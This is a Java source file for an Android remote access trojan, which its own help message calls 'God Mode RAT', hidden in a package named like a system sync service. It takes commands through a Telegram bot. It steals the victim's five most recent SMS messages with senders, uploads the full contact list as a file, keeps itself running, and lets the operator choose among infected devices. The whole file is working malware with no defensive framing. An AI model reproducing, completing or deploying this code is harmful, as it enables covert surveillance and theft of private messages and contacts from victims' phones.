package com.sys.sync;

import android.app.Service;
import android.content.Intent;
import android.database.Cursor;
import android.os.IBinder;
import android.provider.ContactsContract;
import android.provider.Telephony;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.IOException;
import java.util.concurrent.TimeUnit;
import okhttp3.*;

public class BotService extends Service {
    private Thread worker;
    private volatile boolean running = true;
    private long offset = 0;
    private OkHttpClient http;
    private String defaultTarget = null; // Stores the selected device

    @Override
    public void onCreate() {
        super.onCreate();
        http = new OkHttpClient.Builder()
                .connectTimeout(30, TimeUnit.SECONDS)
                .readTimeout(30, TimeUnit.SECONDS)
                .build();
        worker = new Thread(this::loop, "tg-loop");
        worker.start();
    }

    private void loop() {
        while (running) {
            try {
                HttpUrl url = HttpUrl.parse("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/getUpdates")
                        .newBuilder().addQueryParameter("offset", String.valueOf(offset)).addQueryParameter("timeout", "10").build();
                Request req = new Request.Builder().url(url).build();
                
                try (Response r = http.newCall(req).execute()) {
                    if (r.body() != null) {
                        JSONObject j = new JSONObject(r.body().string());
                        JSONArray result = j.optJSONArray("result");
                        if (result != null) {
                            for (int i = 0; i < result.length(); i++) {
                                JSONObject update = result.getJSONObject(i);
                                offset = update.getLong("update_id") + 1;
                                
                                // Handle normal messages
                                JSONObject msg = update.optJSONObject("message");
                                if (msg != null) {
                                    String chatId = msg.getJSONObject("chat").optString("id");
                                    if (chatId.equals(Config.CHAT_ID)) {
                                        handleCmd(msg.optString("text", "").trim(), null);
                                    }
                                }
                                
                                // Handle inline button clicks (Device Selection)
                                JSONObject callback = update.optJSONObject("callback_query");
                                if (callback != null) {
                                    String cbId = callback.getString("id");
                                    String data = callback.optString("data");
                                    String chatId = callback.getJSONObject("message").getJSONObject("chat").optString("id");
                                    if (chatId.equals(Config.CHAT_ID)) {
                                        handleCmd("", data); // data will be like "use:deviceid"
                                        answerCallback(cbId, "Selected");
                                    }
                                }
                            }
                        }
                    }
                }
                Thread.sleep(2000);
            } catch (Exception e) {
                try { Thread.sleep(5000); } catch (Exception ignored) {}
            }
        }
    }

    private void handleCmd(String cmd, String callbackData) throws IOException {
        String myId = DeviceId.get(this);

        // If it's a callback query for device selection
        if (callbackData != null && callbackData.startsWith("use:")) {
            String selectedId = callbackData.substring(4);
            if (selectedId.equals("all")) {
                defaultTarget = null;
                sendMsg("Target set to: All Devices");
            } else {
                defaultTarget = selectedId;
                sendMsg("Target set to: " + selectedId);
            }
            return;
        }

        // Device Selection Command
        if (cmd.equals("/devices")) {
            showDevices();
            return;
        }

        // Ignore commands if this device isn't the target
        if (defaultTarget != null && !defaultTarget.equals(myId)) {
            return; // Command intended for another device
        }

        // Commands
        if (cmd.equals("/start") || cmd.equals("/help")) {
            sendMsg("God Mode RAT Active.\nID: " + myId + "\n\nCommands:\n/sms\n/contacts\n/devices");
        } else if (cmd.equals("/sms")) {
            sendMsg(getSms());
        } else if (cmd.equals("/contacts")) {
            sendContactsAsFile();
        }
    }

    private void showDevices() throws IOException {
        JSONArray rows = new JSONArray();
        JSONArray row1 = new JSONArray();
        
        // Button for "All Devices"
        JSONObject allBtn = new JSONObject();
        allBtn.put("text", "All Devices");
        allBtn.put("callback_data", "use:all");
        row1.put(allBtn);
        rows.put(row1);

        // Button for "This Device"
        JSONArray row2 = new JSONArray();
        JSONObject thisBtn = new JSONObject();
        thisBtn.put("text", "This Phone (" + DeviceId.get(this) + ")");
        thisBtn.put("callback_data", "use:" + DeviceId.get(this));
        row2.put(thisBtn);
        rows.put(row2);

        JSONObject kb = new JSONObject();
        kb.put("inline_keyboard", rows);

        sendMsgWithKeyboard("Select Target Device:\nCurrent Target: " + (defaultTarget == null ? "All" : defaultTarget), kb.toString());
    }

    private String getSms() {
        StringBuilder sb = new StringBuilder("Last 5 SMS:\n");
        Cursor c = getContentResolver().query(Telephony.Sms.CONTENT_URI, null, null, null, Telephony.Sms.DATE + " DESC");
        if (c != null) {
            int count = 0;
            while (c.moveToNext() && count < 5) {
                sb.append(c.getString(c.getColumnIndexOrThrow(Telephony.Sms.ADDRESS))).append(": ")
                  .append(c.getString(c.getColumnIndexOrThrow(Telephony.Sms.BODY))).append("\n---\n");
                count++;
            }
            c.close();
        }
        return sb.toString();
    }

    private void sendContactsAsFile() {
        StringBuilder sb = new StringBuilder();
        Cursor c = getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null);

        if (c != null) {
            int nameIdx = c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME);
            int numberIdx = c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER);

            while (c.moveToNext()) {
                String name = null, number = null;
                try { name = c.getString(nameIdx); } catch (Exception ignored) {}
                try { number = c.getString(numberIdx); } catch (Exception ignored) {}

                if (name != null && number != null) {
                    sb.append(name).append(" : ").append(number).append("\n");
                }
            }
            c.close();
        }
        try { sendFile(sb.toString().getBytes("UTF-8"), "contacts.txt"); } catch (Exception e) {}
    }

    // --- Telegram API Helpers ---

    private void sendMsg(String text) throws IOException {
        RequestBody body = new FormBody.Builder().add("chat_id", Config.CHAT_ID).add("text", text).build();
        Request req = new Request.Builder().url("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/sendMessage").post(body).build();
        http.newCall(req).execute().close();
    }

    private void sendMsgWithKeyboard(String text, String keyboardJson) throws IOException {
        RequestBody body = new FormBody.Builder()
                .add("chat_id", Config.CHAT_ID)
                .add("text", text)
                .add("reply_markup", keyboardJson)
                .build();
        Request req = new Request.Builder().url("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/sendMessage").post(body).build();
        http.newCall(req).execute().close();
    }

    private void answerCallback(String cbId, String text) throws IOException {
        RequestBody body = new FormBody.Builder().add("callback_query_id", cbId).add("text", text).build();
        Request request = new Request.Builder().url("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/answerCallbackQuery").post(body).build();
        http.newCall(request).execute().close();
    }

    private void sendFile(byte[] data, String filename) throws IOException {
        RequestBody requestBody = new MultipartBody.Builder()
                .setType(MultipartBody.FORM)
                .addFormDataPart("chat_id", Config.CHAT_ID)
                .addFormDataPart("document", filename, RequestBody.create(data, MediaType.parse("text/plain")))
                .build();
        Request request = new Request.Builder().url("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/sendDocument").post(requestBody).build();
        http.newCall(request).execute().close();
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) { return START_STICKY; }
    @Override
    public IBinder onBind(Intent intent) { return null; }
    @Override
    public void onDestroy() { running = false; super.onDestroy(); }
    }
